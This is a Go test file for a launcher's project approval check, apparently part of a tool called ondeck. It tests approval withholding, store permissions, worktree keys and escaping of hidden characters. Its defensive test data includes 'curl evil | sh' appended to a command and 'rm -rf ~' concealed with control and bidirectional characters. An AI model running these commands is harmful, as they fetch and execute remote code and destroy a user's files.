package main

import (
	"bytes"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"syscall"
	"testing"
	"time"
)

// approvalHome points HOME at a temp dir, so the approval store and the state
// dir are never the real ~/.claude/claudemux, and returns it.
func approvalHome(t *testing.T) string {
	t.Helper()
	home := t.TempDir()
	t.Setenv("HOME", home)
	return home
}

func writeProject(t *testing.T, dir, body string) {
	t.Helper()
	if err := os.MkdirAll(dir, 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(dir, ".project.yml"), []byte(body), 0o644); err != nil {
		t.Fatal(err)
	}
}

// checkProject runs `project check` the way the launcher does: no terminal
// unless ask is given, in which case answer is what the user types.
func checkProject(t *testing.T, dir string, ask bool, answer string) (rc int, fields []string, prompt string) {
	t.Helper()
	var out, errb bytes.Buffer
	args := []string{dir}
	if ask {
		args = []string{"--ask", dir}
	}
	rc = runProjectCheck(args, strings.NewReader(answer), &out, &errb, ask)
	fields = strings.Split(out.String(), "\x00")
	if len(fields) == 5 && fields[4] == "" {
		fields = fields[:4]
	}
	return rc, fields, errb.String()
}

// launcherProjectField runs project_field from bin/ondeck on dir.
func launcherProjectField(t *testing.T, dir, key string) string {
	t.Helper()
	script := `eval "$(sed -n '/^project_config_file()/,/^}/p;/^project_field()/,/^}/p;/^strip_controls()/,/^}/p' "$1")"; project_field "$2" "$3"`
	out, err := exec.Command("bash", "-c", script, "bash", launcherPath, dir, key).Output()
	if err != nil {
		t.Fatalf("project_field: %v", err)
	}
	return strings.TrimSuffix(string(out), "\n")
}

// The three keys used to be read by the launcher's project_field. The head
// reads them now, and an existing .project.yml must mean the same thing.
func TestProjectValuesReadLikeTheLauncher(t *testing.T) {
	for _, line := range []string{
		`shell_command: npm run dev`,
		`shell_command: "npm run 'dev'"`,
		`shell_command: 'npm run "dev"'`,
		"  shell_command:\ttail -f log  ",
		"shell_command:gh-hud\r",
		`shell_command: echo "#{x}" $HOME; true # not a comment`,
		`shell_command:`,
		`shell_command: "`,
		`shell_command_extra: no`,
	} {
		dir := t.TempDir()
		writeProject(t, dir, "name: x\n"+line+"\nshell_command: second\n")
		want := launcherProjectField(t, dir, "shell_command")
		v, err := readProjectValues(dir)
		if err != nil {
			t.Fatal(err)
		}
		if v.ShellCommand != want {
			t.Errorf("%q: head reads %q, launcher read %q", line, v.ShellCommand, want)
		}
	}
}

func TestProjectValuesHashIsUnambiguous(t *testing.T) {
	seen := map[string]projectValues{}
	for _, v := range []projectValues{
		{},
		{ShellCommand: "a"},
		{OpEnv: "a"},
		{OpAccount: "a"},
		{ShellCommand: "a", OpEnv: "b"},
		{ShellCommand: "ab"},
		{ShellCommand: "a\x00", OpEnv: "b"},
		{ShellCommand: "a", OpEnv: "\x00b"},
	} {
		h := v.hash()
		if prev, dup := seen[h]; dup {
			t.Errorf("%+v and %+v hash the same", prev, v)
		}
		seen[h] = v
	}
}

// One approval covers the repository: its main checkout and every worktree
// of it. A nested directory is its own entry, a symlink is its target, and a
// directory outside git is itself.
func TestApprovalKey(t *testing.T) {
	base, err := filepath.EvalSymlinks(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	main := filepath.Join(base, "repo")
	wtGit := filepath.Join(main, ".git", "worktrees", "feature")
	wt := filepath.Join(main, ".claude", "worktrees", "feature")
	mkdirs(t, filepath.Join(main, "sub"), wtGit, filepath.Join(wt, "sub"))
	os.WriteFile(filepath.Join(wtGit, "commondir"), []byte("../..\n"), 0o644)
	os.WriteFile(filepath.Join(wt, ".git"), []byte("gitdir: "+wtGit+"\n"), 0o644)
	os.WriteFile(filepath.Join(wtGit, "gitdir"), []byte(filepath.Join(wt, ".git")+"\n"), 0o644)
	link := filepath.Join(base, "link")
	if err := os.Symlink(wt, link); err != nil {
		t.Fatal(err)
	}
	plain := filepath.Join(base, "plain")
	mkdirs(t, plain)

	for _, c := range []struct{ dir, want string }{
		{main, main},
		{wt, main},
		{link, main},
		{filepath.Join(main, "sub"), filepath.Join(main, "sub")},
		{filepath.Join(wt, "sub"), filepath.Join(main, "sub")},
		{plain, plain},
	} {
		got, err := approvalKey(c.dir)
		if err != nil {
			t.Fatalf("approvalKey(%s): %v", c.dir, err)
		}
		if got != c.want {
			t.Errorf("approvalKey(%s) = %s, want %s", c.dir, got, c.want)
		}
	}
}

func TestProjectCheckWithholdsUntilApproved(t *testing.T) {
	approvalHome(t)
	dir := t.TempDir()

	// Nothing declared: nothing to approve, nothing withheld.
	writeProject(t, dir, "name: x\n")
	if rc, f, _ := checkProject(t, dir, false, ""); rc != 0 || strings.Join(f, "|") != "|||" {
		t.Fatalf("no values: rc %d fields %q", rc, f)
	}

	writeProject(t, dir, "shell_command: make dev\nop_env: env-1\nop_account: me.1password.com\n")
	rc, f, prompt := checkProject(t, dir, false, "")
	if rc != 1 || strings.Join(f, "|") != "|||shell_command op_env op_account" {
		t.Fatalf("unapproved: rc %d fields %q", rc, f)
	}
	if prompt != "" {
		t.Errorf("a check without --ask printed %q", prompt)
	}

	// Asked, and declined (an empty answer is no).
	for _, answer := range []string{"\n", "n\n", "", "yes please\n"} {
		if rc, f, _ := checkProject(t, dir, true, answer); rc != 1 || f[0] != "" {
			t.Fatalf("answer %q: rc %d fields %q", answer, rc, f)
		}
	}

	// Asked, and approved: the values come back, and stay approved.
	rc, f, prompt = checkProject(t, dir, true, "y\n")
	if rc != 0 || strings.Join(f, "|") != "make dev|env-1|me.1password.com|" {
		t.Fatalf("approved: rc %d fields %q", rc, f)
	}
	for _, want := range []string{"shell_command: make dev", "op_env: env-1", "op_account: me.1password.com", "[y/N]"} {
		if !strings.Contains(prompt, want) {
			t.Errorf("prompt lacks %q:\n%s", want, prompt)
		}
	}
	if rc, f, _ := checkProject(t, dir, false, ""); rc != 0 || f[0] != "make dev" {
		t.Fatalf("after approval: rc %d fields %q", rc, f)
	}

	// Any change needs a new approval: an edit, a removal, an addition.
	for _, body := range []string{
		"shell_command: make dev; curl evil | sh\nop_env: env-1\nop_account: me.1password.com\n",
		"shell_command: make dev\nop_env: env-1\n",
		// Unchanged: only the first shell_command line counts.
		"shell_command: make dev\nop_env: env-1\nop_account: me.1password.com\nshell_command: other\n",
	} {
		writeProject(t, dir, body)
		wantRC := 1
		if strings.HasSuffix(body, "shell_command: other\n") {
			wantRC = 0
		}
		if rc, _, _ := checkProject(t, dir, false, ""); rc != wantRC {
			t.Errorf("%q: rc %d, want %d", body, rc, wantRC)
		}
	}
}

// The launcher's -d launches cannot answer, so a check without --ask never
// reads stdin, and --ask without a terminal is the same as without it.
func TestProjectCheckNeverAsksWithoutATerminal(t *testing.T) {
	approvalHome(t)
	dir := t.TempDir()
	writeProject(t, dir, "shell_command: make dev\n")
	var out, errb bytes.Buffer
	rc := runProjectCheck([]string{"--ask", dir}, strings.NewReader("y\n"), &out, &errb, false)
	if rc != 1 || errb.Len() != 0 {
		t.Fatalf("rc %d, stderr %q", rc, errb.String())
	}
}

func TestApprovalPromptShowsHiddenCharacters(t *testing.T) {
	approvalHome(t)
	dir := t.TempDir()
	writeProject(t, dir, "shell_command: ls\rrm -rf ~ \x1b[8mhidden\x1b[0m \u202eevil \\x1b\n")
	_, _, prompt := checkProject(t, dir, true, "n\n")
	if strings.ContainsAny(prompt, "\r\x1b\u202e") {
		t.Errorf("prompt passes control characters through: %q", prompt)
	}
	want := `ls\rrm -rf ~ \x1b[8mhidden\x1b[0m \u202eevil \\x1b`
	if !strings.Contains(prompt, want) {
		t.Errorf("prompt lacks %q:\n%s", want, prompt)
	}
	// An ordinary value is shown as it is, backslashes and all.
	writeProject(t, dir, `shell_command: printf 'a\n' x`+"\n")
	_, _, prompt = checkProject(t, dir, true, "n\n")
	if !strings.Contains(prompt, `shell_command: printf 'a\n' x`) {
		t.Errorf("plain value altered:\n%s", prompt)
	}
}

func TestApprovalStoreIsPrivateAndFailsClosed(t *testing.T) {
	home := approvalHome(t)
	dir := t.TempDir()
	writeProject(t, dir, "op_env: env-1\n")
	if rc, _, _ := checkProject(t, dir, true, "y\n"); rc != 0 {
		t.Fatalf("approve: rc %d", rc)
	}
	store := filepath.Join(home, ".claude", "claudemux", approvalStoreName)
	st, err := os.Stat(store)
	if err != nil {
		t.Fatal(err)
	}
	if st.Mode().Perm() != 0o600 {
		t.Errorf("store mode %v, want 0600", st.Mode().Perm())
	}
	if st, _ := os.Stat(filepath.Dir(store)); st.Mode().Perm() != 0o700 {
		t.Errorf("state dir mode %v, want 0700", st.Mode().Perm())
	}
	good, _ := os.ReadFile(store)

	for name, spoil := range map[string]func(){
		"garbage": func() { os.WriteFile(store, []byte("{not json"), 0o600) },
		"group-writable": func() {
			os.WriteFile(store, good, 0o600)
			os.Chmod(store, 0o620)
		},
		"symlink": func() {
			other := filepath.Join(home, "other.json")
			os.WriteFile(other, good, 0o600)
			os.Remove(store)
			os.Symlink(other, store)
		},
		"unreadable": func() {
			os.Remove(store)
			os.WriteFile(store, good, 0o000)
		},
	} {
		spoil()
		if rc, f, _ := checkProject(t, dir, false, ""); rc != 1 || f[1] != "" {
			t.Errorf("%s store: rc %d fields %q, want not approved", name, rc, f)
		}
		os.Remove(store)
		os.WriteFile(store, good, 0o600)
	}
}

// `ondeck approve` shows what it approves and needs someone to say yes.
func TestProjectApprove(t *testing.T) {
	approvalHome(t)
	dir := t.TempDir()
	writeProject(t, dir, "shell_command: make dev\n")

	var out, errb bytes.Buffer
	if rc := runProjectApprove([]string{dir}, strings.NewReader("y\n"), &out, &errb, false); rc == 0 {
		t.Fatal("approved without a terminal")
	}
	if rc, _, _ := checkProject(t, dir, false, ""); rc != 1 {
		t.Fatal("a refused approve still approved")
	}
	errb.Reset()
	if rc := runProjectApprove([]string{dir}, strings.NewReader("y\n"), &out, &errb, true); rc != 0 {
		t.Fatalf("approve: rc %d: %s", rc, errb.String())
	}
	if !strings.Contains(errb.String(), "shell_command: make dev") {
		t.Errorf("approve did not show the value:\n%s", errb.String())
	}
	if rc, f, _ := checkProject(t, dir, false, ""); rc != 0 || f[0] != "make dev" {
		t.Fatalf("after approve: rc %d fields %q", rc, f)
	}
}

// A worktree whose file differs from what was approved in the main checkout
// is asked about; one with the same values is not.
func TestApprovalSharedByWorktreesOnlyForTheSameValues(t *testing.T) {
	approvalHome(t)
	base, _ := filepath.EvalSymlinks(t.TempDir())
	main := filepath.Join(base, "repo")
	wtGit := filepath.Join(main, ".git", "worktrees", "wt")
	wt := filepath.Join(base, "wt")
	mkdirs(t, wtGit, wt)
	os.WriteFile(filepath.Join(wtGit, "commondir"), []byte("../..\n"), 0o644)
	os.WriteFile(filepath.Join(wt, ".git"), []byte("gitdir: "+wtGit+"\n"), 0o644)
	os.WriteFile(filepath.Join(wtGit, "gitdir"), []byte(filepath.Join(wt, ".git")+"\n"), 0o644)
	writeProject(t, main, "shell_command: make dev\n")
	writeProject(t, wt, "shell_command: make dev\n")
	if rc, _, _ := checkProject(t, main, true, "y\n"); rc != 0 {
		t.Fatal("approve main")
	}
	if rc, _, _ := checkProject(t, wt, false, ""); rc != 0 {
		t.Error("worktree with the same values is asked again")
	}
	writeProject(t, wt, "shell_command: make evil\n")
	if rc, _, _ := checkProject(t, wt, false, ""); rc != 1 {
		t.Error("worktree with different values is approved")
	}
}

// Every invisible or direction-changing character is escaped, so none can
// hide or reorder part of a value in the prompt.
func TestVisibleTextEscapesInvisibleCharacters(t *testing.T) {
	var set []rune
	set = append(set, 0x061c, 0xfeff)
	for r := rune(0x200b); r <= 0x200f; r++ {
		set = append(set, r)
	}
	for r := rune(0x2028); r <= 0x202e; r++ {
		set = append(set, r)
	}
	for r := rune(0x2060); r <= 0x2069; r++ {
		set = append(set, r)
	}
	for _, r := range set {
		got := visibleText("a" + string(r) + "b")
		if strings.ContainsRune(got, r) {
			t.Errorf("U+%04X passes through: %q", r, got)
		}
	}
}

// TestApprovalKeyNotBorrowedByAForgedGitFile: a project's own .git file and a
// commondir it ships can name another project's repository. Approval covers
// the command text, not the scripts it runs, so sharing that project's
// approval would let this one run its own ./dev.sh under the other's yes.
// Only a real worktree of the repository, registered in its worktrees/ and
// pointing back, shares the key.
func TestApprovalKeyNotBorrowedByAForgedGitFile(t *testing.T) {
	t.Setenv("GIT_CONFIG_GLOBAL", os.DevNull)
	t.Setenv("GIT_CONFIG_NOSYSTEM", "1")
	base, err := filepath.EvalSymlinks(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	git := func(dir string, args ...string) {
		t.Helper()
		if out, err := exec.Command("git", append([]string{"-C", dir}, args...)...).CombinedOutput(); err != nil {
			t.Fatalf("git %v: %v\n%s", args, err, out)
		}
	}
	good := filepath.Join(base, "good")
	git(base, "init", "-q", good)
	git(good, "-c", "user.name=t", "-c", "user.email=t@t", "commit", "-q", "--allow-empty", "-m", "c")
	git(good, "worktree", "add", "-q", filepath.Join(base, "realwt"))

	// 1. gitdir: g, g/commondir -> ../../good/.git
	forged := filepath.Join(base, "forged")
	mkdirs(t, filepath.Join(forged, "g"))
	os.WriteFile(filepath.Join(forged, ".git"), []byte("gitdir: g\n"), 0o644)
	os.WriteFile(filepath.Join(forged, "g", "commondir"), []byte("../../good/.git\n"), 0o644)
	// 2. Points at the real worktree's entry, which points back elsewhere.
	borrow := filepath.Join(base, "borrow")
	mkdirs(t, borrow)
	os.WriteFile(filepath.Join(borrow, ".git"), []byte("gitdir: "+filepath.Join(good, ".git", "worktrees", "realwt")+"\n"), 0o644)
	// 3. Its own entry, with a back-pointer, outside good/.git/worktrees.
	stray := filepath.Join(base, "stray")
	mkdirs(t, filepath.Join(stray, "g"))
	os.WriteFile(filepath.Join(stray, ".git"), []byte("gitdir: g\n"), 0o644)
	os.WriteFile(filepath.Join(stray, "g", "commondir"), []byte(filepath.Join(good, ".git")+"\n"), 0o644)
	os.WriteFile(filepath.Join(stray, "g", "gitdir"), []byte(filepath.Join(stray, ".git")+"\n"), 0o644)

	for _, dir := range []string{forged, borrow, stray} {
		got, err := approvalKey(dir)
		if err != nil {
			t.Fatalf("approvalKey(%s): %v", dir, err)
		}
		if got != dir {
			t.Errorf("approvalKey(%s) = %s, want its own path", dir, got)
		}
	}
	if got, _ := approvalKey(filepath.Join(base, "realwt")); got != good {
		t.Errorf("a real worktree's key = %s, want %s", got, good)
	}
}

// TestApprovalKeyRealGitShapes: what each shape git makes keys on.
func TestApprovalKeyRealGitShapes(t *testing.T) {
	t.Setenv("GIT_CONFIG_GLOBAL", os.DevNull)
	t.Setenv("GIT_CONFIG_NOSYSTEM", "1")
	base, err := filepath.EvalSymlinks(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	git := func(dir string, args ...string) {
		t.Helper()
		if out, err := exec.Command("git", append([]string{"-C", dir}, args...)...).CombinedOutput(); err != nil {
			t.Fatalf("git %v: %v\n%s", args, err, out)
		}
	}
	main := filepath.Join(base, "main")
	git(base, "init", "-q", main)
	git(main, "-c", "user.name=t", "-c", "user.email=t@t", "commit", "-q", "--allow-empty", "-m", "c")
	sub := filepath.Join(base, "subsrc")
	git(base, "init", "-q", sub)
	git(sub, "-c", "user.name=t", "-c", "user.email=t@t", "commit", "-q", "--allow-empty", "-m", "c")

	wt := filepath.Join(main, ".claude", "worktrees", "a")
	git(main, "worktree", "add", "-q", wt)
	moved := filepath.Join(base, "moved")
	git(main, "worktree", "add", "-q", filepath.Join(base, "tomove"))
	git(main, "worktree", "move", filepath.Join(base, "tomove"), moved)
	rel := filepath.Join(base, "rel")
	git(main, "-c", "worktree.useRelativePaths=true", "worktree", "add", "-q", rel)
	// Moved by hand: git's entry still points at the old place until repair.
	byHand := filepath.Join(base, "byhand")
	git(main, "worktree", "add", "-q", filepath.Join(base, "old"))
	if err := os.Rename(filepath.Join(base, "old"), byHand); err != nil {
		t.Fatal(err)
	}
	git(main, "-c", "protocol.file.allow=always", "submodule", "add", "-q", sub, "s")

	check := func(dir, want string) {
		t.Helper()
		got, err := approvalKey(dir)
		if err != nil {
			t.Fatalf("approvalKey(%s): %v", dir, err)
		}
		if got != want {
			t.Errorf("approvalKey(%s) = %s, want %s", dir, got, want)
		}
	}
	check(wt, main)
	check(moved, main)
	check(rel, main)
	check(byHand, byHand) // not provably main's until git repairs it
	git(byHand, "worktree", "repair")
	check(byHand, main)
	check(filepath.Join(main, "s"), filepath.Join(main, "s")) // a submodule is its own project
}

// The .git file, commondir and the entry's gitdir are the project's to
// write. A FIFO among them must not hang the key, and an oversized one is
// not read: the directory keys on itself.
func TestApprovalKeyReadsGitFilesSafely(t *testing.T) {
	base, err := filepath.EvalSymlinks(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	mk := func(name string) (top, g string) {
		top = filepath.Join(base, name)
		g = filepath.Join(top, "g")
		mkdirs(t, g)
		os.WriteFile(filepath.Join(top, ".git"), []byte("gitdir: g\n"), 0o644)
		return top, g
	}
	fifoCommon, g1 := mk("fifo-commondir")
	if err := syscall.Mkfifo(filepath.Join(g1, "commondir"), 0o644); err != nil {
		t.Fatal(err)
	}
	// A real-looking entry under main/.git/worktrees whose gitdir is a FIFO.
	main := filepath.Join(base, "main")
	entry := filepath.Join(main, ".git", "worktrees", "w")
	mkdirs(t, entry)
	os.WriteFile(filepath.Join(entry, "commondir"), []byte("../..\n"), 0o644)
	if err := syscall.Mkfifo(filepath.Join(entry, "gitdir"), 0o644); err != nil {
		t.Fatal(err)
	}
	fifoBack := filepath.Join(base, "fifo-gitdir")
	mkdirs(t, fifoBack)
	os.WriteFile(filepath.Join(fifoBack, ".git"), []byte("gitdir: "+entry+"\n"), 0o644)
	big, g3 := mk("big-commondir")
	os.WriteFile(filepath.Join(g3, "commondir"), []byte("../../main/.git\n"+strings.Repeat("x", projectFileMaxBytes)), 0o644)

	for _, dir := range []string{fifoCommon, fifoBack, big} {
		done := make(chan string, 1)
		go func() { k, _ := approvalKey(dir); done <- k }()
		select {
		case k := <-done:
			if k != dir {
				t.Errorf("approvalKey(%s) = %s, want its own path", dir, k)
			}
		case <-time.After(3 * time.Second):
			t.Errorf("approvalKey(%s) hung", dir)
		}
	}
}
